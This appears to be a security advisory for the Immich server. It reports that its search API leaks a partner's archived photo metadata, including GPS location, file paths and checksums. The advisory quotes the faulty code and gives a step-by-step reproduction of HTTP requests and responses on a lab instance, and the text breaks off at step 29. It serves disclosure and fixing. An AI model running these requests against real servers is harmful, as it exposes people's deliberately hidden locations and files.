# Partner can read the sharer's archived asset metadata through the search API

## Summary

Immich partner sharing is documented and enforced as **non-archived-only**. The timeline endpoint rejects *archive*, *trashed*, *favorited* and *locked* assets when another user is the target, direct asset access is blocked, and earlier security advisories fixed archive leaks on `/api/timeline/bucket` (GHSA-j722-3hvf-c9vr) and `/api/map/markers` (GHSA-hv27-723h-qfjq).

The search API never applies that invariant. In v3.4.2 a partner account that has enabled the sharer's assets in its timeline can receive the sharer's **archived** assets from `POST /api/search/metadata` (both the legacy flat request shape and the v3 `filter` shape), `POST /api/search/statistics`, `POST /api/search/random` and `POST /api/search/large-assets`. The response discloses the asset `id`, `visibility: "archive"`, `originalPath`, `originalFileName`, `checksum`, `thumbhash`, capture time, `description`, and the full EXIF/GPS block (`latitude`, `longitude`, `city`, `state`, `country`). Asset bytes remain protected: for the same partner, `GET /api/assets/{id}` returns 400, the thumbnail returns 400, the original returns 404, and the timeline endpoint refuses archive for another user with a 400 invariant error.

This is the same impact class the project has repeatedly fixed for other partner-facing endpoints; the search endpoints are the remaining unprotected path.

## Affected version

- Package: `immich` (Immich server)
- Tested: v3.4.2, commit `b6b4b80df113656bfa4872cab31c7319e89438a9` (latest stable release at the time of testing)
- The same logic is present on `main` / v4.0.0-rc.0 (`getUserIdsToSearch`, `searchAssetBuilderLegacy`, `searchAssetBuilder`).

## Severity

CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N — 4.3 (Medium)

CWE-200: Exposure of Sensitive Information to an Unauthorized Actor
CWE-863: Incorrect Authorization

The vector follows the project's own scoring for the same asset class in GHSA-j722-3hvf-c9vr and GHSA-hv27-723h-qfjq (archived assets disclosed to a partner, confidentiality only). The information is metadata, not the media bytes, but it includes GPS coordinates and on-disk paths of assets the sharer deliberately hid from the partner.

## Root cause

`SearchService.getUserIdsToSearch()` merges every partner with `timelineEnabled: true` into the search universe for every visibility except `locked`:

`server/src/services/search.service.ts`, lines 356-365:
```ts
private async getUserIdsToSearch(auth: AuthDto, visibility?: AssetVisibility): Promise<string[]> {
  // Locked assets are personal. Never include partner IDs, regardless of A's elevated session.
  if (visibility === AssetVisibility.Locked) {
    return [auth.user.id];
  }
  const partnerIds = await getMyPartnerIds({
    userId: auth.user.id,
    repository: this.partnerRepository,
    timelineEnabled: true,
  });
  return [auth.user.id, ...partnerIds];
}
```

The legacy builder then selects `ownerId IN (caller, partners)` and, for the default `not-locked` visibility, only excludes `locked`:

`server/src/utils/database.ts`, lines 433-446 and 501:
```ts
export function searchAssetBuilderLegacy(kysely: Kysely<DB>, options: AssetSearchBuilderOptions) {
  ...
    .$if(!!options.visibility, (qb) =>
      options.visibility === 'not-locked'
        ? qb.where('asset.visibility', '!=', AssetVisibility.Locked)
        : qb.where('asset.visibility', '=', options.visibility!),
    )
    .$if(!!options.viewingUserId, (qb) =>
      qb.where((eb) =>
        eb.or([eb('asset.visibility', '!=', AssetVisibility.Locked), eb('asset.ownerId', '=', options.viewingUserId!)]),
      ),
    )
  ...
    .$if(!!options.userIds, (qb) => qb.where('asset.ownerId', '=', anyUuid(options.userIds!)))
```

The v3 structured builder repeats the omission: `ownerId IN scope.userIds` plus a `locked`-only visibility check:

`server/src/utils/database.ts`, lines 807-828:
```ts
export function searchAssetBuilder(kysely: Kysely<DB>, options: AssetSearchBuilderV3Options, scope: AssetSearchScope) {
  const filter = options.filter ?? {};
  ...
  const ownershipPredicate = (eb: AssetExpressionBuilder) => eb('asset.ownerId', '=', anyUuid(scope.userIds));
  ...
      .$if(scopeGlobally, (qb) => qb.where(ownershipPredicate))
      .where((eb) =>
        eb.or([eb('asset.visibility', '!=', AssetVisibility.Locked), eb('asset.ownerId', '=', scope.lockedOwnerId)]),
      )
```

The same applies to every entry point that calls the builder: `searchMetadata`, `searchStatistics`, `searchRandom`, `searchLargeAssets` and `searchSmart` in `server/src/services/search.service.ts` (lines 74-193). `searchStatistics` is especially direct: it passes the caller-supplied `visibility` straight into the query, so `{"visibility": "archive"}` becomes a count query over the partner's archived assets.

By contrast, the timeline code states the intended boundary explicitly:

`server/src/services/timeline.service.ts`, lines 57-69:
```ts
const includesOtherUsers = dto.withPartners || (dto.userId && dto.userId !== auth.user.id);
if (includesOtherUsers) {
  dto.visibility ??= AssetVisibility.Timeline;
  if (dto.visibility !== AssetVisibility.Timeline || dto.isTrashed || dto.isFavorite !== undefined) {
    throw new BadRequestException(
      'Only non-archived, non-trashed, non-favorited, non-locked assets can be requested for other users',
    );
  }
}
```

The search path has no equivalent check for `archive`.

## Reproduction

The instance was built with the official `immich-server:v3.4.2` image, PostgreSQL 17 + pgvector and Redis 7, with machine learning disabled. `http://127.0.0.1:21680` is the server. The credentials and bearer tokens below are lab values; each request used the `x-immich-user-token` header.

### Setup

**Step 1 — administrator sign-up** (first-run bootstrap)

```http
POST /api/auth/admin-sign-up HTTP/1.1
Host: 127.0.0.1:21680
Content-Type: application/json
Content-Length: 78

{"email": "admin@immich.local", "name": "Admin", "password": "Sup3r!Passw0rd"}
```
```
HTTP/1.1 201 Created
Content-Type: application/json; charset=utf-8
Content-Length: 488

{"id":"1f617a87-b576-4088-8ea7-d8fc9daccd31", ... (488 bytes; user object truncated) ... "isAdmin":true, ...}
```

**Step 2 — administrator login**

```http
POST /api/auth/login HTTP/1.1
Host: 127.0.0.1:21680
Content-Type: application/json
Content-Length: 61

{"email": "admin@immich.local", "password": "Sup3r!Passw0rd"}
```
```
HTTP/1.1 201 Created
Content-Type: application/json; charset=utf-8
Content-Length: 241

{"accessToken":"tBU6RfSFhjkM4tKk0qqoQkNdadLUpnGmYCSTXCEX9w","userId":"1f617a87-b576-4088-8ea7-d8fc9daccd31","userEmail":"admin@immich.local","name":"Admin","isAdmin":true,"profileImagePath":"","shouldChangePassword":true,"isOnboarded":false}
```

**Step 3 — create the victim account (Alice)**

```http
POST /api/admin/users HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: tBU6RfSFhjkM4tKk0qqoQkNdadLUpnGmYCSTXCEX9w
Content-Type: application/json
Content-Length: 78

{"email": "alice@immich.local", "name": "Alice", "password": "Sup3r!Passw0rd"}
```
```
HTTP/1.1 201 Created
Content-Type: application/json; charset=utf-8
Content-Length: 485

{"id":"6732bcf4-7023-4db2-8630-19c49821fdba","email":"alice@immich.local", ... (485 bytes) ... "isAdmin":false, ...}
```

**Step 4 — create the attacker account (Bob)**

```http
POST /api/admin/users HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: tBU6RfSFhjkM4tKk0qqoQkNdadLUpnGmYCSTXCEX9w
Content-Type: application/json
Content-Length: 74

{"email": "bob@immich.local", "name": "Bob", "password": "Sup3r!Passw0rd"}
```
```
HTTP/1.1 201 Created
Content-Type: application/json; charset=utf-8
Content-Length: 481

{"id":"3e88431a-587a-4352-8c42-899cc2224aab","email":"bob@immich.local", ... (481 bytes) ... "isAdmin":false, ...}
```

**Step 5 — Alice logs in**

```http
POST /api/auth/login HTTP/1.1
Host: 127.0.0.1:21680
Content-Type: application/json
Content-Length: 61

{"email": "alice@immich.local", "password": "Sup3r!Passw0rd"}
```
```
HTTP/1.1 201 Created
Content-Type: application/json; charset=utf-8
Content-Length: 242

{"accessToken":"h2QmU4s2ZRTkvePH4tXgCvs59AwJrHAGdp6RjTrix8","userId":"6732bcf4-7023-4db2-8630-19c49821fdba","userEmail":"alice@immich.local","name":"Alice","isAdmin":false,"profileImagePath":"","shouldChangePassword":true,"isOnboarded":false}
```

**Step 6 — Alice uploads the asset she will archive**

```bash
curl -sS -X POST 'http://127.0.0.1:21680/api/assets' \
  -H 'x-immich-user-token: h2QmU4s2ZRTkvePH4tXgCvs59AwJrHAGdp6RjTrix8' \
  -F 'file=@secret_archived.jpg;type=image/jpeg' \
  -F 'fileCreatedAt=2020-02-02T10:00:00.000Z' \
  -F 'fileModifiedAt=2020-02-02T10:00:00.000Z'
```
The file part is a 160-byte 1x1 JPEG named `secret_archived.jpg`. Response:
```
HTTP/1.1 201 Created
Content-Type: application/json; charset=utf-8
Content-Length: 64

{"id":"d3574861-cfdd-4182-ae64-9afcc943e2bf","status":"created"}
```

**Step 7 — Alice sets a GPS position and a description on the asset**

```http
PUT /api/assets HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: h2QmU4s2ZRTkvePH4tXgCvs59AwJrHAGdp6RjTrix8
Content-Type: application/json
Content-Length: 141

{"ids": ["d3574861-cfdd-4182-ae64-9afcc943e2bf"], "description": "r3-archived-secret-marker", "latitude": 35.658034, "longitude": 139.701636}
```
```
HTTP/1.1 204 No Content
Content-Length: 0
```

**Step 8 — Alice archives the asset**

```http
PUT /api/assets HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: h2QmU4s2ZRTkvePH4tXgCvs59AwJrHAGdp6RjTrix8
Content-Type: application/json
Content-Length: 74

{"ids": ["d3574861-cfdd-4182-ae64-9afcc943e2bf"], "visibility": "archive"}
```
```
HTTP/1.1 204 No Content
Content-Length: 0
```

**Step 9 — Alice adds Bob as a partner**

```http
POST /api/partners HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: h2QmU4s2ZRTkvePH4tXgCvs59AwJrHAGdp6RjTrix8
Content-Type: application/json
Content-Length: 56

{"sharedWithId": "3e88431a-587a-4352-8c42-899cc2224aab"}
```
```
HTTP/1.1 201 Created
Content-Type: application/json; charset=utf-8
Content-Length: 201

{"id":"3e88431a-587a-4352-8c42-899cc2224aab","email":"bob@immich.local","name":"Bob","profileImagePath":"","avatarColor":"pink","profileChangedAt":"2026-12-07T14:55:49.846163+00:00","inTimeline":false}
```

**Step 10 — Bob logs in**

```http
POST /api/auth/login HTTP/1.1
Host: 127.0.0.1:21680
Content-Type: application/json
Content-Length: 59

{"email": "bob@immich.local", "password": "Sup3r!Passw0rd"}
```
```
HTTP/1.1 201 Created
Content-Type: application/json; charset=utf-8
Content-Length: 235

{"accessToken":"LnBsJJKmJnbZupKSTtLFpYM3lVB8eTbf39QAF2Y","userId":"3e88431a-587a-4352-8c42-899cc2224aab","userEmail":"bob@immich.local","name":"Bob","isAdmin":false,"profileImagePath":"","shouldChangePassword":true,"isOnboarded":false}
```

**Step 11 — Bob enables Alice's assets in his timeline** (the normal partner setting)

```http
PUT /api/partners/6732bcf4-7023-4db2-8630-19c49821fdba HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: LnBsJJKmJnbZupKSTtLFpYM3lVB8eTbf39QAF2Y
Content-Type: application/json
Content-Length: 20

{"inTimeline": true}
```
```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 204

{"id":"6732bcf4-7023-4db2-8630-19c49821fdba","email":"alice@immich.local","name":"Alice","profileImagePath":"","avatarColor":"blue","profileChangedAt":"2026-12-07T14:55:49.796761+00:00","inTimeline":true}
```

**Step 12 — Alice logs in again and adds one normal (non-archived) asset**

```http
POST /api/auth/login HTTP/1.1
Host: 127.0.0.1:21680
Content-Type: application/json
Content-Length: 61

{"email": "alice@immich.local", "password": "Sup3r!Passw0rd"}
```
```
HTTP/1.1 201 Created
Content-Type: application/json; charset=utf-8
Content-Length: 242

{"accessToken":"VQTAJT0qNHVT5wWDx6DO8uVORnIaaBUgTFNaRlmgwA","userId":"6732bcf4-7023-4db2-8630-19c49821fdba","userEmail":"alice@immich.local","name":"Alice","isAdmin":false,"profileImagePath":"","shouldChangePassword":true,"isOnboarded":false}
```

**Step 13 — Alice uploads a normal timeline asset**

```bash
curl -sS -X POST 'http://127.0.0.1:21680/api/assets' \
  -H 'x-immich-user-token: VQTAJT0qNHVT5wWDx6DO8uVORnIaaBUgTFNaRlmgwA' \
  -F 'file=@public_timeline.png;type=image/png' \
  -F 'fileCreatedAt=2020-03-03T10:00:00.000Z' \
  -F 'fileModifiedAt=2020-03-03T10:00:00.000Z'
```
The file part is a 70-byte 1x1 PNG named `public_timeline.png`. Response:
```
HTTP/1.1 201 Created
Content-Type: application/json; charset=utf-8
Content-Length: 64

{"id":"e6f9e8c8-ee2f-4b4f-8662-363e8f164402","status":"created"}
```

### Attack

**Step 14 — Bob logs in again for the attack session**

```http
POST /api/auth/login HTTP/1.1
Host: 127.0.0.1:21680
Content-Type: application/json
Content-Length: 59

{"email": "bob@immich.local", "password": "Sup3r!Passw0rd"}
```
```
HTTP/1.1 201 Created
Content-Type: application/json; charset=utf-8
Content-Length: 238

{"accessToken":"c9jP6xT2cVuuJk6i7NGHQSgRoOoBnF8xorW1bx99iY","userId":"3e88431a-587a-4352-8c42-899cc2224aab","userEmail":"bob@immich.local","name":"Bob","isAdmin":false,"profileImagePath":"","shouldChangePassword":true,"isOnboarded":false}
```

**Step 15 — Bob searches his metadata scope (legacy request shape) and receives Alice's archived asset**

```http
POST /api/search/metadata HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: c9jP6xT2cVuuJk6i7NGHQSgRoOoBnF8xorW1bx99iY
Content-Type: application/json
Content-Length: 31

{"withExif": true, "size": 100}
```
```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 2795

{"albums":{"total":0,"count":0,"items":[],"facets":[]},"assets":{"total":2,"count":2,"items":[{"id":"e6f9e8c8-ee2f-4b4f-8662-363e8f164402","createdAt":"2026-12-07T14:56:37.338Z","ownerId":"6732bcf4-7023-4db2-8630-19c49821fdba","libraryId":null,"type":"IMAGE","originalPath":"/usr/src/app/upload/upload/6732bcf4-7023-4db2-8630-19c49821fdba/b4/95/b495edd3-b713-4c3d-bf1c-0a0bd14c59c3.png","originalFileName":"public_timeline.png","originalMimeType":"image/png","thumbhash":"1furBX93CPeIh3B/+AiIgIAICPeIh3B/+A==","fileCreatedAt":"2020-03-03T10:00:00.000Z","fileModifiedAt":"2020-03-03T10:00:00.000Z","localDateTime":"2020-03-03T10:00:00.000Z","updatedAt":"2026-12-07T14:56:37.399Z","isFavorite":false,"isArchived":false,"isTrashed":false,"visibility":"timeline","duration":null,"exifInfo":{"make":null,"model":null,"exifImageWidth":1,"exifImageHeight":1,"fileSizeInByte":70,"orientation":null,"dateTimeOriginal":"2020-03-03T10:00:00+00:00","modifyDate":"2020-03-03T10:00:00+00:00","timeZone":null,"lensModel":null,"fNumber":null,"focalLength":null,"iso":null,"exposureTime":null,"latitude":null,"longitude":null,"city":null,"state":null,"country":null,"description":"","projectionType":null,"rating":null},"livePhotoVideoId":null,"people":[],"checksum":"srvnY8fhgox1DVP3hVBwmm/qGb4=","isOffline":false,"hasMetadata":true,"duplicateId":null,"resized":true,"width":1,"height":1,"isEdited":false},{"id":"d3574861-cfdd-4182-ae64-9afcc943e2bf","createdAt":"2026-12-07T14:55:49.953Z","ownerId":"6732bcf4-7023-4db2-8630-19c49821fdba","libraryId":null,"type":"IMAGE","originalPath":"/usr/src/app/upload/upload/6732bcf4-7023-4db2-8630-19c49821fdba/54/42/5442091f-6672-4c28-90e2-bd5b7a8d3069.jpg","originalFileName":"secret_archived.jpg","originalMimeType":"image/jpeg","thumbhash":"Pwh+BwAI9wiIh4hwj3CI+AiIAAAAAAAA","fileCreatedAt":"2020-02-02T10:00:00.000Z","fileModifiedAt":"2020-02-02T10:00:00.000Z","localDateTime":"2020-02-02T10:00:00.000Z","updatedAt":"2026-12-07T14:55:50.431Z","isFavorite":false,"isArchived":true,"isTrashed":false,"visibility":"archive","duration":null,"exifInfo":{"make":null,"model":null,"exifImageWidth":1,"exifImageHeight":1,"fileSizeInByte":160,"orientation":null,"dateTimeOriginal":"2020-02-02T10:00:00+00:00","modifyDate":"2020-02-02T10:00:00+00:00","timeZone":"Asia/Tokyo","lensModel":null,"fNumber":null,"focalLength":null,"iso":null,"exposureTime":null,"latitude":35.658034,"longitude":139.701636,"city":"Sakuragaokachō","state":"Tokyo","country":"Japan","description":"r3-archived-secret-marker","projectionType":null,"rating":null},"livePhotoVideoId":null,"people":[],"checksum":"Ljq7aeS2RRxwkSGcpGZFj6Y3Oa0=","isOffline":false,"hasMetadata":true,"duplicateId":null,"resized":true,"width":1,"height":1,"isEdited":false}],"facets":[],"nextPage":null,"nextCursor":null}}
```
The second item in `assets.items` is Alice's archived asset (`visibility: "archive"`, `isArchived: true`) with `originalPath`, `originalFileName: "secret_archived.jpg"`, `checksum`, and `exifInfo.latitude: 35.658034`, `longitude: 139.701636`, `city: "Sakuragaokachō"`, `state: "Tokyo"`, `country: "Japan"`, `description: "r3-archived-secret-marker"`. The first item is the normal timeline asset, present as a control.

**Step 16 — the same partner's timeline view of Alice contains only the non-archived asset**

```http
GET /api/timeline/bucket?userId=6732bcf4-7023-4db2-8630-19c49821fdba&timeBucket=2020-03-01 HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: c9jP6xT2cVuuJk6i7NGHQSgRoOoBnF8xorW1bx99iY
```
```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 476

{"duration":[null],"id":["e6f9e8c8-ee2f-4b4f-8662-363e8f164402"],"visibility":["timeline"],"isFavorite":[false],"isImage":[true],"isTrashed":[false],"livePhotoVideoId":[null],"fileCreatedAt":["2020-03-03T10:00:00"],"localOffsetHours":[0],"createdAt":["2026-12-07T14:56:37.338832"],"ownerId":["6732bcf4-7023-4db2-8630-19c49821fdba"],"projectionType":[null],"ratio":[1.000],"status":["active"],"thumbhash":["1furBX93CPeIh3B/+AiIgIAICPeIh3B/+A=="],"city":[null],"country":[null]}
```

**Step 17 — the timeline endpoint refuses archive for another user**

```http
GET /api/timeline/bucket?userId=6732bcf4-7023-4db2-8630-19c49821fdba&timeBucket=2020-02-01&visibility=archive HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: c9jP6xT2cVuuJk6i7NGHQSgRoOoBnF8xorW1bx99iY
```
```
HTTP/1.1 400 Bad Request
Content-Type: application/json; charset=utf-8
Content-Length: 111

{"message":"Only non-archived, non-trashed, non-favorited, non-locked assets can be requested for other users"}
```

**Step 18 — the timeline bucket list contains no archive bucket**

```http
GET /api/timeline/buckets?userId=6732bcf4-7023-4db2-8630-19c49821fdba HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: c9jP6xT2cVuuJk6i7NGHQSgRoOoBnF8xorW1bx99iY
```
```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 39

[{"timeBucket":"2020-03-01","count":1}]
```

**Step 19 — Bob starts a second session**

```http
POST /api/auth/login HTTP/1.1
Host: 127.0.0.1:21680
Content-Type: application/json
Content-Length: 59

{"email": "bob@immich.local", "password": "Sup3r!Passw0rd"}
```
```
HTTP/1.1 201 Created
Content-Type: application/json; charset=utf-8
Content-Length: 239

{"accessToken":"5dp4fCtq1hwlPlAT06JZ9sVDhXbeLhjNB280skdRO8I","userId":"3e88431a-587a-4352-8c42-899cc2224aab","userEmail":"bob@immich.local","name":"Bob","isAdmin":false,"profileImagePath":"","shouldChangePassword":true,"isOnboarded":false}
```

**Step 20 — statistics over the default scope counts both assets**

```http
POST /api/search/statistics HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: 5dp4fCtq1hwlPlAT06JZ9sVDhXbeLhjNB280skdRO8I
Content-Type: application/json
Content-Length: 2

{}
```
```
HTTP/1.1 200 OK
Content-Length: 11

{"total":2}
```

**Step 21 — statistics explicitly scoped to archive count the hidden asset**

```http
POST /api/search/statistics HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: 5dp4fCtq1hwlPlAT06JZ9sVDhXbeLhjNB280skdRO8I
Content-Type: application/json
Content-Length: 25

{"visibility": "archive"}
```
```
HTTP/1.1 200 OK
Content-Length: 11

{"total":1}
```

**Step 22 — the v3 statistics shape behaves the same**

```http
POST /api/search/statistics HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: 5dp4fCtq1hwlPlAT06JZ9sVDhXbeLhjNB280skdRO8I
Content-Type: application/json
Content-Length: 14

{"filter": {}}
```
```
HTTP/1.1 200 OK
Content-Length: 11

{"total":2}
```

**Step 23 — the v3 metadata search shape returns the full archived record**

```http
POST /api/search/metadata HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: 5dp4fCtq1hwlPlAT06JZ9sVDhXbeLhjNB280skdRO8I
Content-Type: application/json
Content-Length: 78

{"filter": {"visibility": {"in": ["archive"]}}, "withExif": true, "size": 100}
```
```
HTTP/1.1 200 OK
Content-Length: 1498

{"albums":{"total":0,"count":0,"items":[],"facets":[]},"assets":{"total":1,"count":1,"items":[{"id":"d3574861-cfdd-4182-ae64-9afcc943e2bf","createdAt":"2026-12-07T14:55:49.953Z","ownerId":"6732bcf4-7023-4db2-8630-19c49821fdba","libraryId":null,"type":"IMAGE","originalPath":"/usr/src/app/upload/upload/6732bcf4-7023-4db2-8630-19c49821fdba/54/42/5442091f-6672-4c28-90e2-bd5b7a8d3069.jpg","originalFileName":"secret_archived.jpg","originalMimeType":"image/jpeg","thumbhash":"Pwh+BwAI9wiIh4hwj3CI+AiIAAAAAAAA","fileCreatedAt":"2020-02-02T10:00:00.000Z","fileModifiedAt":"2020-02-02T10:00:00.000Z","localDateTime":"2020-02-02T10:00:00.000Z","updatedAt":"2026-12-07T14:55:50.431Z","isFavorite":false,"isArchived":true,"isTrashed":false,"visibility":"archive","duration":null,"exifInfo":{"make":null,"model":null,"exifImageWidth":1,"exifImageHeight":1,"fileSizeInByte":160,"orientation":null,"dateTimeOriginal":"2020-02-02T10:00:00+00:00","modifyDate":"2020-02-02T10:00:00+00:00","timeZone":"Asia/Tokyo","lensModel":null,"fNumber":null,"focalLength":null,"iso":null,"exposureTime":null,"latitude":35.658034,"longitude":139.701636,"city":"Sakuragaokachō","state":"Tokyo","country":"Japan","description":"r3-archived-secret-marker","projectionType":null,"rating":null},"livePhotoVideoId":null,"people":[],"checksum":"Ljq7aeS2RRxwkSGcpGZFj6Y3Oa0=","isOffline":false,"hasMetadata":true,"duplicateId":null,"resized":true,"width":1,"height":1,"isEdited":false}],"facets":[],"nextPage":null,"nextCursor":null}}
```

**Step 24 — the random endpoint returns the archived asset first**

```http
POST /api/search/random HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: 5dp4fCtq1hwlPlAT06JZ9sVDhXbeLhjNB280skdRO8I
Content-Type: application/json
Content-Length: 31

{"size": 100, "withExif": true}
```
```
HTTP/1.1 200 OK
Content-Length: 2654

[{"id":"d3574861-cfdd-4182-ae64-9afcc943e2bf","createdAt":"2026-12-07T14:55:49.953Z","ownerId":"6732bcf4-7023-4db2-8630-19c49821fdba","libraryId":null,"type":"IMAGE","originalPath":"/usr/src/app/upload/upload/6732bcf4-7023-4db2-8630-19c49821fdba/54/42/5442091f-6672-4c28-90e2-bd5b7a8d3069.jpg","originalFileName":"secret_archived.jpg","originalMimeType":"image/jpeg","thumbhash":"Pwh+BwAI9wiIh4hwj3CI+AiIAAAAAAAA","fileCreatedAt":"2020-02-02T10:00:00.000Z","fileModifiedAt":"2020-02-02T10:00:00.000Z","localDateTime":"2020-02-02T10:00:00.000Z","updatedAt":"2026-12-07T14:55:50.431Z","isFavorite":false,"isArchived":true,"isTrashed":false,"visibility":"archive","duration":null,"exifInfo":{"make":null,"model":null,"exifImageWidth":1,"exifImageHeight":1,"fileSizeInByte":160,"orientation":null,"dateTimeOriginal":"2020-02-02T10:00:00+00:00","modifyDate":"2020-02-02T10:00:00+00:00","timeZone":"Asia/Tokyo","lensModel":null,"fNumber":null,"focalLength":null,"iso":null,"exposureTime":null,"latitude":35.658034,"longitude":139.701636,"city":"Sakuragaokachō","state":"Tokyo","country":"Japan","description":"r3-archived-secret-marker","projectionType":null,"rating":null},"livePhotoVideoId":null,"people":[],"checksum":"Ljq7aeS2RRxwkSGcpGZFj6Y3Oa0=","isOffline":false,"hasMetadata":true,"duplicateId":null,"resized":true,"width":1,"height":1,"isEdited":false},{"id":"e6f9e8c8-ee2f-4b4f-8662-363e8f164402","createdAt":"2026-12-07T14:56:37.338Z","ownerId":"6732bcf4-7023-4db2-8630-19c49821fdba","libraryId":null,"type":"IMAGE","originalPath":"/usr/src/app/upload/upload/6732bcf4-7023-4db2-8630-19c49821fdba/b4/95/b495edd3-b713-4c3d-bf1c-0a0bd14c59c3.png","originalFileName":"public_timeline.png","originalMimeType":"image/png","thumbhash":"1furBX93CPeIh3B/+AiIgIAICPeIh3B/+A==","fileCreatedAt":"2020-03-03T10:00:00.000Z","fileModifiedAt":"2020-03-03T10:00:00.000Z","localDateTime":"2020-03-03T10:00:00.000Z","updatedAt":"2026-12-07T14:56:37.399Z","isFavorite":false,"isArchived":false,"isTrashed":false,"visibility":"timeline","duration":null,"exifInfo":{"make":null,"model":null,"exifImageWidth":1,"exifImageHeight":1,"fileSizeInByte":70,"orientation":null,"dateTimeOriginal":"2020-03-03T10:00:00+00:00","modifyDate":"2020-03-03T10:00:00+00:00","timeZone":null,"lensModel":null,"fNumber":null,"focalLength":null,"iso":null,"exposureTime":null,"latitude":null,"longitude":null,"city":null,"state":null,"country":null,"description":"","projectionType":null,"rating":null},"livePhotoVideoId":null,"people":[]
...
```
The response is 2,654 bytes; the capture was truncated at 2,500 bytes, so the closing bracket of the JSON array is not shown here. The archived asset object at the start of the array is complete.

**Step 25 — the large-assets endpoint returns the same archived record**

```http
POST /api/search/large-assets HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: 5dp4fCtq1hwlPlAT06JZ9sVDhXbeLhjNB280skdRO8I
Content-Type: application/json
Content-Length: 31

{"size": 100, "withExif": true}
```
```
HTTP/1.1 200 OK
Content-Length: 2654

[{"id":"d3574861-cfdd-4182-ae64-9afcc943e2bf","createdAt":"2026-12-07T14:55:49.953Z","ownerId":"6732bcf4-7023-4db2-8630-19c49821fdba","libraryId":null,"type":"IMAGE","originalPath":"/usr/src/app/upload/upload/6732bcf4-7023-4db2-8630-19c49821fdba/54/42/5442091f-6672-4c28-90e2-bd5b7a8d3069.jpg","originalFileName":"secret_archived.jpg","originalMimeType":"image/jpeg","thumbhash":"Pwh+BwAI9wiIh4hwj3CI+AiIAAAAAAAA","fileCreatedAt":"2020-02-02T10:00:00.000Z","fileModifiedAt":"2020-02-02T10:00:00.000Z","localDateTime":"2020-02-02T10:00:00.000Z","updatedAt":"2026-12-07T14:55:50.431Z","isFavorite":false,"isArchived":true,"isTrashed":false,"visibility":"archive","duration":null,"exifInfo":{"make":null,"model":null,"exifImageWidth":1,"exifImageHeight":1,"fileSizeInByte":160,"orientation":null,"dateTimeOriginal":"2020-02-02T10:00:00+00:00","modifyDate":"2020-02-02T10:00:00+00:00","timeZone":"Asia/Tokyo","lensModel":null,"fNumber":null,"focalLength":null,"iso":null,"exposureTime":null,"latitude":35.658034,"longitude":139.701636,"city":"Sakuragaokachō","state":"Tokyo","country":"Japan","description":"r3-archived-secret-marker","projectionType":null,"rating":null},"livePhotoVideoId":null,"people":[],"checksum":"Ljq7aeS2RRxwkSGcpGZFj6Y3Oa0=","isOffline":false,"hasMetadata":true,"duplicateId":null,"resized":true,"width":1,"height":1,"isEdited":false},{"id":"e6f9e8c8-ee2f-4b4f-8662-363e8f164402","createdAt":"2026-12-07T14:56:37.338Z","ownerId":"6732bcf4-7023-4db2-8630-19c49821fdba","libraryId":null,"type":"IMAGE","originalPath":"/usr/src/app/upload/upload/6732bcf4-7023-4db2-8630-19c49821fdba/b4/95/b495edd3-b713-4c3d-bf1c-0a0bd14c59c3.png","originalFileName":"public_timeline.png","originalMimeType":"image/png","thumbhash":"1furBX93CPeIh3B/+AiIgIAICPeIh3B/+A==","fileCreatedAt":"2020-03-03T10:00:00.000Z","fileModifiedAt":"2020-03-03T10:00:00.000Z","localDateTime":"2020-03-03T10:00:00.000Z","updatedAt":"2026-12-07T14:56:37.399Z","isFavorite":false,"isArchived":false,"isTrashed":false,"visibility":"timeline","duration":null,"exifInfo":{"make":null,"model":null,"exifImageWidth":1,"exifImageHeight":1,"fileSizeInByte":70,"orientation":null,"dateTimeOriginal":"2020-03-03T10:00:00+00:00","modifyDate":"2020-03-03T10:00:00+00:00","timeZone":null,"lensModel":null,"fNumber":null,"focalLength":null,"iso":null,"exposureTime":null,"latitude":null,"longitude":null,"city":null,"state":null,"country":null,"description":"","projectionType":null,"rating":null},"livePhotoVideoId":null,"people":[]
...
```
The response is 2,654 bytes; the capture was truncated at 2,500 bytes.

### Access-control checks with the same partner account

The following requests were made with Bob's first session token (`LnBsJJKmJnbZupKSTtLFpYM3lVB8eTbf39QAF2Y`) against the same archived asset. They confirm that only the search path is affected.

**Step 26 — direct asset read**

```http
GET /api/assets/d3574861-cfdd-4182-ae64-9afcc943e2bf HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: LnBsJJKmJnbZupKSTtLFpYM3lVB8eTbf39QAF2Y
```
```
HTTP/1.1 400 Bad Request
Content-Type: application/json; charset=utf-8
Content-Length: 47

{"message":"Not found or no asset.read access"}
```

**Step 27 — thumbnail**

```http
GET /api/assets/d3574861-cfdd-4182-ae64-9afcc943e2bf/thumbnail HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: LnBsJJKmJnbZupKSTtLFpYM3lVB8eTbf39QAF2Y
```
```
HTTP/1.1 400 Bad Request
Content-Type: application/json; charset=utf-8
Content-Length: 47

{"message":"Not found or no asset.view access"}
```

**Step 28 — original file**

```http
GET /api/assets/d3574861-cfdd-4182-ae64-9afcc943e2bf/original HTTP/1.1
Host: 127.0.0.1:21680
x-immich-user-token: LnBsJJKmJnbZupKSTtLFpYM3lVB8eTbf39QAF2Y
```
```
HTTP/1.1 404 Not Found
Content-Type: application/json; charset=utf-8
Content-Length: 23

{"message":"Not Found"}
```

**Step 29 — map markers (the endpoint fixed by GHSA-hv27-723h-qfjq) remain empty**

```http
GET /api/map/markers?withPartners=true&isArchived=true HTTP/1.1
